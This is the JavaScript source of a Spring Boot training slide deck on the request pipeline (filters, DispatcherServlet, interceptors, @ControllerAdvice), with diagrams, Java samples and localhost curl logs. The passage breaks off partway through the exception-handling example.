/**
 * sb-04-4 — Spring Boot · Chapter 4 · Lesson 4.4 "The request pipeline: DispatcherServlet, filters and interceptors".
 * Source: ngu-canh/bai-web.html (Spring Boot 4.1.2 / Tomcat 11.0.27, Java 21; Express 5.3.0 / Node 22.22.2).
 */
import { lamDeck, java, js, term, bang, two, cot, box, steps, cards, icards, iconSvg, flow, vsd, c } from './_sb-chung.mjs';

export const deck = {
  key: 'sb-04-4',
  code: 'SB 4.4',
  title: 'The request pipeline: DispatcherServlet, filters & interceptors',
  sub: 'Filter · DispatcherServlet · HandlerInterceptor · @ControllerAdvice · Log injection',
};

/* SVG 1: Everyday analogy — parcel arriving at the Alpha building. */
const alphaBuilding = () => `<svg viewBox="0 0 1110 290" width="1110" height="290" font-family="Arial">
  <defs>
    <marker id="arB" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="arR" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
  </defs>
  <rect x="26" y="4" width="198" height="30" rx="15" fill="#fdf0ee" stroke="#c0392b" stroke-width="2"/>
  <text x="125" y="25" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">oversized? stopped!</text>
  <line x1="125" y1="34" x2="125" y2="52" stroke="#c0392b" stroke-width="2.5" marker-end="url(#arR)"/>

  <g>
    <rect x="10" y="56" width="230" height="186" rx="14" fill="#eef4fa" stroke="#336791" stroke-width="3"/>
    <text x="125" y="90" text-anchor="middle" font-size="21" font-weight="800" fill="#336791">Security gate</text>
    <text x="125" y="118" text-anchor="middle" font-size="18" font-weight="700" fill="#245077">= Servlet Filter</text>
    <line x1="34" y1="132" x2="216" y2="132" stroke="#c9dbec" stroke-width="1.5"/>
    <text x="125" y="160" text-anchor="middle" font-size="16" fill="#444">sees every parcel</text>
    <text x="125" y="186" text-anchor="middle" font-size="16" fill="#444">refuses oversized ones</text>
    <text x="125" y="212" text-anchor="middle" font-size="16" fill="#444">stamps a tracking ID</text>
  </g>
  <line x1="242" y1="148" x2="284" y2="148" stroke="#b85a2b" stroke-width="3.5" marker-end="url(#arB)"/>

  <g>
    <rect x="290" y="56" width="244" height="186" rx="14" fill="#fff7ef" stroke="#e08a1e" stroke-width="3"/>
    <text x="412" y="90" text-anchor="middle" font-size="20" font-weight="800" fill="#b85a2b">Floor receptionist</text>
    <text x="412" y="118" text-anchor="middle" font-size="18" font-weight="700" fill="#9a4a12">= HandlerInterceptor</text>
    <line x1="314" y1="132" x2="510" y2="132" stroke="#f0d4b8" stroke-width="1.5"/>
    <text x="412" y="160" text-anchor="middle" font-size="16" fill="#444">knows room &amp; person</text>
    <text x="412" y="186" text-anchor="middle" font-size="16" fill="#444">checks opening hours</text>
    <text x="412" y="212" text-anchor="middle" font-size="16" fill="#444">times the visit</text>
  </g>
  <line x1="536" y1="148" x2="578" y2="148" stroke="#b85a2b" stroke-width="3.5" marker-end="url(#arB)"/>

  <g>
    <rect x="584" y="56" width="218" height="186" rx="14" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="3"/>
    <text x="693" y="90" text-anchor="middle" font-size="21" font-weight="800" fill="#1f6b40">Office person</text>
    <text x="693" y="118" text-anchor="middle" font-size="18" font-weight="700" fill="#2f7d4f">= @RestController</text>
    <line x1="608" y1="132" x2="778" y2="132" stroke="#c3e2cf" stroke-width="1.5"/>
    <text x="693" y="164" text-anchor="middle" font-size="16" fill="#444">handles the parcel</text>
    <text x="693" y="192" text-anchor="middle" font-size="16" fill="#444">runs business logic</text>
  </g>
  <line x1="804" y1="148" x2="852" y2="148" stroke="#c0392b" stroke-width="3" stroke-dasharray="7 5" marker-end="url(#arR)"/>
  <text x="828" y="134" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">error</text>

  <g>
    <rect x="858" y="56" width="242" height="186" rx="14" fill="#fdf0ee" stroke="#c0392b" stroke-width="3"/>
    <text x="979" y="90" text-anchor="middle" font-size="20" font-weight="800" fill="#a52a1d">Complaints desk</text>
    <text x="979" y="118" text-anchor="middle" font-size="18" font-weight="700" fill="#c0392b">= @ControllerAdvice</text>
    <line x1="882" y1="132" x2="1076" y2="132" stroke="#efc6c0" stroke-width="1.5"/>
    <text x="979" y="164" text-anchor="middle" font-size="16" fill="#444">catches failures</text>
    <text x="979" y="192" text-anchor="middle" font-size="16" fill="#444">writes standard reply</text>
  </g>

  <text x="555" y="276" text-anchor="middle" font-size="18" font-weight="700" fill="#404040">Each station sits closer to the handler and knows more context than the one before it.</text>
</svg>`;

/* SVG 2: Bottom-up stack layers beside the real /trace stack. */
const stackLayers = () => `<svg viewBox="0 0 530 342" width="530" height="342" font-family="Arial">
  <defs><marker id="upA" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker></defs>
  <line x1="34" y1="332" x2="34" y2="14" stroke="#b85a2b" stroke-width="4" marker-end="url(#upA)"/>
  <text x="18" y="175" text-anchor="middle" font-size="16" font-weight="800" fill="#b85a2b" transform="rotate(-90 18 175)">READ BOTTOM → TOP</text>

  <rect x="64" y="6" width="460" height="72" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="84" y="34" font-size="20" font-weight="800" fill="#1f6b40">4. HandlerAdapter → Controller</text>
  <text x="84" y="60" font-size="16" fill="#444">Resolves args (4.3) &amp; calls Method.invoke</text>

  <rect x="64" y="92" width="460" height="72" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="84" y="120" font-size="20" font-weight="800" fill="#b85a2b">3. DispatcherServlet</text>
  <text x="84" y="146" font-size="16" fill="#444">Finds handler in map (4.1), runs interceptors</text>

  <rect x="64" y="178" width="460" height="72" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="84" y="206" font-size="20" font-weight="800" fill="#245077">2. Servlet Filter Chain</text>
  <text x="84" y="232" font-size="16" fill="#444">Nested chain.doFilter — runs before &amp; after</text>

  <rect x="64" y="264" width="460" height="72" rx="12" fill="#fdf0ee" stroke="#b85a2b" stroke-width="2.5"/>
  <text x="84" y="292" font-size="20" font-weight="800" fill="#9a4a12">1. Tomcat (ThreadPoolExecutor)</text>
  <text x="84" y="318" font-size="16" fill="#444">Socket (NioEndpoint) → HTTP parse → valves</text>
</svg>`;

/* SVG 3: Full Spring MVC pipeline (inbound + outbound + Spring Security). */
const pipelineSvg = () => `<svg viewBox="0 0 1110 380" width="1110" height="380" font-family="Arial">
  <defs>
    <marker id="pB" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="pR" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
    <marker id="pG" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <rect x="6" y="6" width="1098" height="368" rx="16" fill="#fafbfd" stroke="#cbd6e2" stroke-width="2" stroke-dasharray="8 6"/>
  <text x="26" y="36" font-size="18" font-weight="800" fill="#245077">ONE TOMCAT THREAD  ·  INBOUND REQUEST →</text>

  <rect x="24" y="54" width="140" height="84" rx="12" fill="#fff7ef" stroke="#b85a2b" stroke-width="2.5"/>
  <text x="94" y="89" text-anchor="middle" font-size="19" font-weight="800" fill="#9a4a12">Tomcat</text>
  <text x="94" y="117" text-anchor="middle" font-size="16" fill="#555">HTTP · valves</text>

  <line x1="166" y1="96" x2="196" y2="96" stroke="#b85a2b" stroke-width="3" marker-end="url(#pB)"/>

  <rect x="200" y="54" width="194" height="84" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="297" y="89" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">Spring Security</text>
  <text x="297" y="117" text-anchor="middle" font-size="16" fill="#555">FilterChainProxy</text>

  <line x1="396" y1="96" x2="426" y2="96" stroke="#b85a2b" stroke-width="3" marker-end="url(#pB)"/>

  <rect x="430" y="54" width="178" height="84" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="519" y="89" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">App Filters</text>
  <text x="519" y="117" text-anchor="middle" font-size="16" fill="#555">chain.doFilter()</text>

  <line x1="610" y1="96" x2="640" y2="96" stroke="#b85a2b" stroke-width="3" marker-end="url(#pB)"/>

  <rect x="644" y="54" width="212" height="84" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="750" y="89" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">DispatcherServlet</text>
  <text x="750" y="117" text-anchor="middle" font-size="16" fill="#555">HandlerMapping</text>

  <line x1="858" y1="96" x2="888" y2="96" stroke="#b85a2b" stroke-width="3" marker-end="url(#pB)"/>

  <rect x="892" y="54" width="194" height="84" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="989" y="89" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">preHandle →</text>
  <text x="989" y="117" text-anchor="middle" font-size="16" fill="#555">HandlerAdapter</text>

  <line x1="989" y1="140" x2="989" y2="206" stroke="#2f7d4f" stroke-width="3.5" marker-end="url(#pG)"/>

  <rect x="866" y="212" width="220" height="84" rx="12" fill="#2f7d4f" stroke="#1f6b40" stroke-width="3"/>
  <text x="976" y="247" text-anchor="middle" font-size="20" font-weight="800" fill="#fff">@RestController</text>
  <text x="976" y="275" text-anchor="middle" font-size="16" fill="#e6f5ec">your Java method</text>

  <line x1="864" y1="254" x2="792" y2="254" stroke="#c0392b" stroke-width="3" stroke-dasharray="6 4" marker-end="url(#pR)"/>
  <text x="828" y="241" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">throws</text>

  <rect x="562" y="212" width="224" height="84" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="674" y="247" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">@ControllerAdvice</text>
  <text x="674" y="275" text-anchor="middle" font-size="16" fill="#555">@ExceptionHandler</text>

  <path d="M920,212 C920,170 480,170 480,208" fill="none" stroke="#2f7d4f" stroke-width="3" marker-end="url(#pG)"/>
  <text x="698" y="172" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">normal return (converters write JSON)</text>

  <line x1="560" y1="268" x2="522" y2="268" stroke="#c0392b" stroke-width="3" stroke-dasharray="6 4" marker-end="url(#pR)"/>

  <rect x="264" y="212" width="252" height="84" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="390" y="247" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">postHandle (if ok)</text>
  <text x="390" y="275" text-anchor="middle" font-size="16" fill="#555">then afterCompletion</text>

  <line x1="262" y1="254" x2="226" y2="254" stroke="#b85a2b" stroke-width="3" marker-end="url(#pB)"/>

  <rect x="24" y="212" width="196" height="84" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="122" y="247" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">Filters unwind</text>
  <text x="122" y="275" text-anchor="middle" font-size="16" fill="#555">finally · HTTP out</text>

  <text x="555" y="346" text-anchor="middle" font-size="17" font-weight="700" fill="#404040">← OUTBOUND RESPONSE  ·  Spring Security = DelegatingFilterProxy → FilterChainProxy before MVC</text>
</svg>`;

/* SVG 4: 6-step happy path flow (Request 1). */
const happyFlow = () => {
  const items = [
    ['Filter →', 'GET /labs', '#336791'],
    ['preHandle', 'labs()', '#e08a1e'],
    ['Controller', 'returns list', '#2f7d4f'],
    ['postHandle', 'ran (ok)', '#e08a1e'],
    ['afterCompletion', 'ex=-', '#2f7d4f'],
    ['Filter ←', '200 · 1 ms', '#336791'],
  ];
  const w = 1110, h = 104, gap = 24, bw = (w - gap * 5) / 6;
  let s = `<svg viewBox="0 0 ${w} ${h}" width="${w}" height="${h}" font-family="Arial">` +
    `<defs><marker id="hf" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker></defs>`;
  items.forEach(([t, sub, m], i) => {
    const x = i * (bw + gap);
    s += `<rect x="${x + 2}" y="8" width="${bw - 4}" height="86" rx="12" fill="${m}" fill-opacity=".1" stroke="${m}" stroke-width="2.5"/>`;
    s += `<text x="${x + bw / 2}" y="44" text-anchor="middle" font-size="17" font-weight="800" fill="${m}">${t}</text>`;
    s += `<text x="${x + bw / 2}" y="72" text-anchor="middle" font-size="16" fill="#555">${sub}</text>`;
    if (i < 5) s += `<line x1="${x + bw + 1}" y1="51" x2="${x + bw + gap - 3}" y2="51" stroke="#b85a2b" stroke-width="3" marker-end="url(#hf)"/>`;
  });
  return s + '</svg>';
};

/* SVG 5: Exception detour skipping postHandle (Request 2). */
const exceptionFlow = () => `<svg viewBox="0 0 1110 156" width="1110" height="156" font-family="Arial">
  <defs>
    <marker id="exB" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="exG" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <rect x="6" y="56" width="154" height="72" rx="11" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="83" y="86" text-anchor="middle" font-size="18" font-weight="800" fill="#245077">preHandle</text>
  <text x="83" y="112" text-anchor="middle" font-size="16" fill="#555">book()</text>
  <line x1="162" y1="92" x2="188" y2="92" stroke="#b85a2b" stroke-width="3" marker-end="url(#exB)"/>

  <rect x="192" y="56" width="184" height="72" rx="11" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="284" y="86" text-anchor="middle" font-size="18" font-weight="800" fill="#a52a1d">book() throws</text>
  <text x="284" y="112" text-anchor="middle" font-size="16" fill="#555">IllegalStateEx</text>
  <line x1="378" y1="92" x2="404" y2="92" stroke="#b85a2b" stroke-width="3" marker-end="url(#exB)"/>

  <rect x="408" y="56" width="174" height="72" rx="11" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="495" y="86" text-anchor="middle" font-size="18" font-weight="800" fill="#b85a2b">ApiAdvice</text>
  <text x="495" y="112" text-anchor="middle" font-size="16" fill="#555">turns into 409</text>

  <rect x="610" y="84" width="150" height="66" rx="11" fill="#fdf0ee" stroke="#c0392b" stroke-width="2" stroke-dasharray="6 4" opacity=".82"/>
  <text x="685" y="112" text-anchor="middle" font-size="18" font-weight="700" fill="#a52a1d" text-decoration="line-through">postHandle</text>
  <text x="685" y="138" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b">✗ SKIPPED</text>

  <path d="M552,56 C595,26 772,26 822,53" fill="none" stroke="#2f7d4f" stroke-width="3.5" marker-end="url(#exG)"/>
  <text x="686" y="20" text-anchor="middle" font-size="16" font-weight="800" fill="#1f6b40">skips postHandle</text>

  <rect x="786" y="56" width="176" height="72" rx="11" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="874" y="86" text-anchor="middle" font-size="18" font-weight="800" fill="#1f6b40">afterCompletion</text>
  <text x="874" y="112" text-anchor="middle" font-size="16" fill="#555">ex=- (handled)</text>
  <line x1="964" y1="92" x2="988" y2="92" stroke="#b85a2b" stroke-width="3" marker-end="url(#exB)"/>

  <rect x="992" y="56" width="112" height="72" rx="11" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="1048" y="86" text-anchor="middle" font-size="18" font-weight="800" fill="#245077">Filter ←</text>
  <text x="1048" y="112" text-anchor="middle" font-size="16" fill="#555">409 · 2ms</text>
</svg>`;

/* SVG 6: Platform thread pool vs Virtual threads — same pipeline & MDC. */
const virtualThreadSvg = () => `<svg viewBox="0 0 1110 232" width="1110" height="232" font-family="Arial">
  <defs><marker id="vtA" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker></defs>
  <rect x="8" y="8" width="516" height="216" rx="14" fill="#eef4fa" stroke="#336791" stroke-width="3"/>
  <text x="266" y="42" text-anchor="middle" font-size="21" font-weight="800" fill="#245077">Default: Tomcat Platform Pool</text>
  <rect x="96" y="56" width="340" height="34" rx="17" fill="#336791"/>
  <text x="266" y="79" text-anchor="middle" font-size="17" font-weight="700" fill="#fff" font-family="Menlo,monospace">http-nio-8080-exec-7</text>

  <rect x="30" y="112" width="102" height="44" rx="8" fill="#fff" stroke="#336791" stroke-width="2"/>
  <text x="81" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">Filters</text>
  <line x1="133" y1="134" x2="151" y2="134" stroke="#b85a2b" stroke-width="2.5" marker-end="url(#vtA)"/>
  <rect x="154" y="112" width="114" height="44" rx="8" fill="#fff" stroke="#e08a1e" stroke-width="2"/>
  <text x="211" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b">Dispatcher</text>
  <line x1="269" y1="134" x2="287" y2="134" stroke="#b85a2b" stroke-width="2.5" marker-end="url(#vtA)"/>
  <rect x="290" y="112" width="106" height="44" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="2"/>
  <text x="343" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">Controller</text>
  <line x1="397" y1="134" x2="415" y2="134" stroke="#b85a2b" stroke-width="2.5" marker-end="url(#vtA)"/>
  <rect x="418" y="112" width="84" height="44" rx="8" fill="#fff" stroke="#336791" stroke-width="2"/>
  <text x="460" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">Out</text>
  <text x="266" y="198" text-anchor="middle" font-size="17" fill="#333">Thread reused ⇒ 1 thread/req · clean MDC in finally</text>

  <text x="555" y="124" text-anchor="middle" font-size="30" font-weight="800" fill="#b85a2b">=</text>
  <text x="555" y="150" text-anchor="middle" font-size="16" font-weight="700" fill="#666">same</text>

  <rect x="586" y="8" width="516" height="216" rx="14" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="3"/>
  <text x="844" y="42" text-anchor="middle" font-size="21" font-weight="800" fill="#1f6b40">Virtual Threads (Java 21)</text>
  <rect x="674" y="56" width="340" height="34" rx="17" fill="#2f7d4f"/>
  <text x="844" y="79" text-anchor="middle" font-size="17" font-weight="700" fill="#fff" font-family="Menlo,monospace">tomcat-handler-0</text>

  <rect x="608" y="112" width="102" height="44" rx="8" fill="#fff" stroke="#336791" stroke-width="2"/>
  <text x="659" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">Filters</text>
  <line x1="711" y1="134" x2="729" y2="134" stroke="#b85a2b" stroke-width="2.5" marker-end="url(#vtA)"/>
  <rect x="732" y="112" width="114" height="44" rx="8" fill="#fff" stroke="#e08a1e" stroke-width="2"/>
  <text x="789" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b">Dispatcher</text>
  <line x1="847" y1="134" x2="865" y2="134" stroke="#b85a2b" stroke-width="2.5" marker-end="url(#vtA)"/>
  <rect x="868" y="112" width="106" height="44" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="2"/>
  <text x="921" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">Controller</text>
  <line x1="975" y1="134" x2="993" y2="134" stroke="#b85a2b" stroke-width="2.5" marker-end="url(#vtA)"/>
  <rect x="996" y="112" width="84" height="44" rx="8" fill="#fff" stroke="#336791" stroke-width="2"/>
  <text x="1038" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">Out</text>
  <text x="844" y="198" text-anchor="middle" font-size="17" fill="#333">1 virtual thread/req ⇒ identical pipeline &amp; MDC</text>
</svg>`;

/* Line-art icons for icards. */
const icoFile = iconSvg('<path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/>', '#336791');
const icoArrow = iconSvg('<polyline points="15 10 20 15 15 20"/><path d="M4 4v7a4 4 0 0 0 4 4h12"/>', '#e08a1e');
const icoFilter = iconSvg('<polygon points="22 3 2 3 10 12.46 10 19 14 21 14 12.46 22 3"/>', '#c0392b');
const icoSearch = iconSvg('<circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/>', '#336791');
const icoLayers = iconSvg('<polygon points="12 2 2 7 12 12 22 7 12 2"/><polyline points="2 17 12 22 22 17"/><polyline points="2 12 12 17 22 12"/>', '#e08a1e');
const icoShield = iconSvg('<path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/>', '#c0392b');

export const slides = lamDeck({ chuong: 'Chapter 4 — REST controllers', bai: '4.4' }, [
  {
    cover: true,
    t: 'The request pipeline:<br>DispatcherServlet, filters<br>&amp; interceptors',
    sub: 'From network socket to @GetMapping —<br>where cross-cutting code belongs, and how logs get forged.',
  },

  {
    t: 'What you will get from this lesson',
    to: true,
    giua: true,
    body: `
${steps([
  `<b>The real call stack:</b> ~50 calls from a Tomcat socket to ${c('@GetMapping')} on one thread`,
  `<b>Three Spring hooks:</b> Servlet <b>Filter</b>, <b>HandlerInterceptor</b>, and ${c('@ControllerAdvice')}`,
  `<b>Live runs on 4 requests:</b> ${c('200')}, exception ${c('409')}, ${c('404')} ERROR dispatch, and ${c('413')} cap`,
  `<b>Hacker corner:</b> log injection (<b>CWE-117</b>), <b>Log4Shell (CVE-2021-44228)</b> &amp; two defences`,
])}
${flow([
  { t: '1. Call stack', s: '/trace (~50 calls)', mau: '#336791' },
  { t: '2. Three hooks', s: 'Filter · MVC · Advice', mau: '#e08a1e' },
  { t: '3. Live runs', s: '200 · 409 · 404 · 413', mau: '#2f7d4f' },
  { t: '4. Security', s: 'CWE-117 &amp; Log4Shell', mau: '#c0392b' },
], { h: 104, fs: 21 })}
${box('🔁 Coming from Express?', 'Express has one middleware list. Spring splits it: <b>Filter</b> = before the router, <b>HandlerInterceptor</b> = matched route, <b>@ControllerAdvice</b> = 4-arg error middleware.', 'lam')}`,
  },

  {
    t: 'Everyday example first: a parcel to the Alpha building',
    body: `
${alphaBuilding()}
<p style="font-size:22px;margin:0">Between the socket and your controller sit ~50 Java calls. When you need work on <b>every</b> request (request IDs, body limits, timing, auth), pick the station that knows just enough.</p>
${two(
  box('Filter = front gate', 'Sees <b>every</b> parcel — even for rooms that do not exist. Can refuse oversized parcels and stamp a tracking ID before entering.', 'lam'),
  box('Interceptor = floor receptionist', 'Already knows the <b>room and person</b> (controller method). If the person fails, the <b>complaints desk</b> writes the standard reply.', 'xanh'),
)}`,
  },

  {
    t: 'The real call stack: ask the JVM (/trace)',
    body: `
${two(
  term(`$ curl localhost:8080/trace
   LabController.trace
   Method.invoke
   InvocableHandlerMethod.doInvoke
   RequestMappingHandlerAdapter.invokeHandlerMethod
   DispatcherServlet.doDispatch
   ApplicationFilterChain.doFilter
   BodyLimitFilter.doFilterInternal
   CharacterEncodingFilter.doFilterInternal
   RequestIdFilter.doFilterInternal
   StandardWrapperValve.invoke
   Http11Processor.service
   NioEndpoint$SocketProcessor.doRun
   ThreadPoolExecutor.runWorker
   Thread.run`, { sm: true, hl: [2, 6, 8, 10, 14] }),
  stackLayers(),
)}
${box('One thread from socket to controller and back', `That is why a slow controller holds a Tomcat worker thread (lesson 2.5), and why per-request data can live in a ${c('ThreadLocal')} such as logging MDC — as long as you clean it up.`, 'lam')}`,
  },

  {
    t: 'Full Spring MVC pipeline — and where Security sits',
    body: `
${pipelineSvg()}
${box('Nested unwinding', `Each filter calls ${c('chain.doFilter(req, res)')}: code <b>before</b> it runs on the way in, and code <b>after</b> it (in ${c('finally')}) runs on the way out with the final HTTP status.`, 'xanh')}`,
  },

  {
    t: 'Component 1: Servlet Filter (RequestIdFilter)',
    body: `
${java(`@Component @Order(Ordered.HIGHEST_PRECEDENCE)
public class RequestIdFilter extends OncePerRequestFilter {
    private static final Pattern SAFE = Pattern.compile("[A-Za-z0-9-]{8,64}");
    @Override protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res,
            FilterChain chain) throws ServletException, IOException {
        String rid = req.getHeader("X-Request-Id");
        if (rid == null || !SAFE.matcher(rid).matches())
            rid = UUID.randomUUID().toString().substring(0, 8); // never trust client header
        MDC.put("rid", rid); res.setHeader("X-Request-Id", rid); long t0 = System.nanoTime();
        log.info("[filter] → {} {}", req.getMethod(), req.getRequestURI());
        try { chain.doFilter(req, res); } finally {
            log.info("[filter] ← {} {} ms", res.getStatus(), (System.nanoTime() - t0) / 1_000_000);
            MDC.remove("rid");                                   // Tomcat thread will be reused!
        } } }`, { sm: true, hl: [1, 7, 9, 11, 13] })}
${cards([
  ['Runs first (@Order)', `${c('HIGHEST_PRECEDENCE')} puts it ahead of Spring Boot’s filters so every log line gets ${c('rid')}.`],
  ['Validates header', `Only ${c('[A-Za-z0-9-]{8,64}')} is accepted; anything hostile is replaced with a fresh UUID prefix.`],
  ['Cleans MDC in finally', `Tomcat reuses worker threads across requests — forgetting ${c('MDC.remove')} leaks old IDs.`],
], 3)}`,
  },

  {
    t: 'Short-circuiting early: BodyLimitFilter (413 in 0 ms)',
    body: `
${java(`@Component @Order(1)
public class BodyLimitFilter extends OncePerRequestFilter {
    private static final long MAX = 1_000_000; // 1 MB
    @Override protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res,
            FilterChain chain) throws ServletException, IOException {
        if (req.getContentLengthLong() > MAX) {
            res.sendError(413, "body too large"); return; // stop — never calls chain.doFilter
        }
        chain.doFilter(req, res); } }`, { sm: true, hl: [6, 7] })}
${term(`$ curl -H 'Content-Type: application/json' --data-binary @/tmp/sbh/big.json -w '%{http_code}\\n' …/bookings
413
INFO  [nio-8080-exec-5] [rid=3889f5e3] RequestIdFilter: [filter] → POST /bookings
INFO  [nio-8080-exec-5] [rid=3889f5e3] RequestIdFilter: [filter] ← 413 0 ms
INFO  [nio-8080-exec-5] [rid=] TimingInterceptor: [interceptor] preHandle → BasicErrorController.error`, { sm: true, hl: [2, 4] })}
${box('Watch out for chunked bodies', `The 30 MB body from lesson 4.3 is refused in <b>0 ms</b> before Jackson parses a byte. With chunked encoding a client can omit ${c('Content-Length')} — also cap the stream or enforce at the reverse proxy.`, '')}`,
  },

  {
    t: 'Component 2 & 3: HandlerInterceptor & @RestControllerAdvice',
    body: `
${java(`@Component
public class TimingInterceptor implements HandlerInterceptor {
    @Override public boolean preHandle(HttpServletRequest req, HttpServletResponse res, Object handler) {
        String name = handler instanceof HandlerMethod hm
            ? hm.getBeanType().getSimpleName() + "." + hm.getMethod().getName()
            : handler.getClass().getSimpleName();
        log.info("[interceptor] preHandle → {}", name);
        return true;                                       // false stops here — controller not called
    }
    @Override public void postHandle(..., ModelAndView mv) { log.info("[interceptor] postHandle"); }
    @Override public void afterCompletion(..., Exception ex) {
        log.info("[interceptor] afterCompletion ex={}", ex == null ? "-" : ex.getClass().getSimpleName());
    } }`, { sm: true, hl: [4, 8, 10, 11] })}
${two(
  java(`@Configuration
public class WebConfig implements WebMvcConfigurer {
    // @Component alone is NOT enough!
    @Override public void addInterceptors(
            InterceptorRegistry reg) {
        reg.addInterceptor(timing).addPathPatterns("/**");
    } }`, { sm: true, hl: [3, 6] }),
  java(`@RestControllerAdvice
public class ApiAdvice {
    @ExceptionHandler(IllegalStateException.class)
    public ResponseEntity<Map<String, String>> conflict(
            IllegalStateException e) {
        return ResponseEntity.status(409)
            .body(Map.of("error", e.getMessage())); } }`, { sm: true, hl: [1, 3, 6] }),
)}`,
  },

  {
    t: 'Request 1: everything works (GET /labs → 200)',
    body: `
${term(`$ curl -i localhost:8080/labs -H 'X-Request-Id: req-an-0001'
HTTP/1.1 200
X-Request-Id: req-an-0001
["AI-01","IOT-02"]
# log:
INFO  [nio-8080-exec-7] [rid=req-an-0001] RequestIdFilter: [filter] → GET /labs
INFO  [nio-8080-exec-7] [rid=req-an-0001] TimingInterceptor: [interceptor] preHandle → LabController.labs
INFO  [nio-8080-exec-7] [rid=req-an-0001] LabController: [controller] labs() trên luồng http-nio-8080-exec-7
INFO  [nio-8080-exec-7] [rid=req-an-0001] TimingInterceptor: [interceptor] postHandle
INFO  [nio-8080-exec-7] [rid=req-an-0001] TimingInterceptor: [interceptor] afterCompletion ex=-
INFO  [nio-8080-exec-7] [rid=req-an-0001] RequestIdFilter: [filter] ← 200 1 ms`, { sm: true, hl: [3, 7, 11] })}
${happyFlow()}
${box('Every line carries rid=req-an-0001', `Because ${c('RequestIdFilter')} placed the ID in MDC, searching logs for ${c('X-Request-Id')} isolates one user’s request among hundreds interleaved.`, 'lam')}`,
  },

  {
    t: 'Request 2: controller throws (POST /bookings → 409)',
    body: `
${term(`$ curl -X POST localhost:8080/bookings -H 'Content-Type: application/json' -d '{"lab":"AI-01"}'
{"error":"lab AI-01 đã kín giờ này"}
# log:
INFO  [nio-8080-exec-9] [rid=c8baf0d7] RequestIdFilter: [filter] → POST /bookings
INFO  [nio-8080-exec-9] [rid=c8baf0d7] TimingInterceptor: [interceptor] preHandle → LabController.book
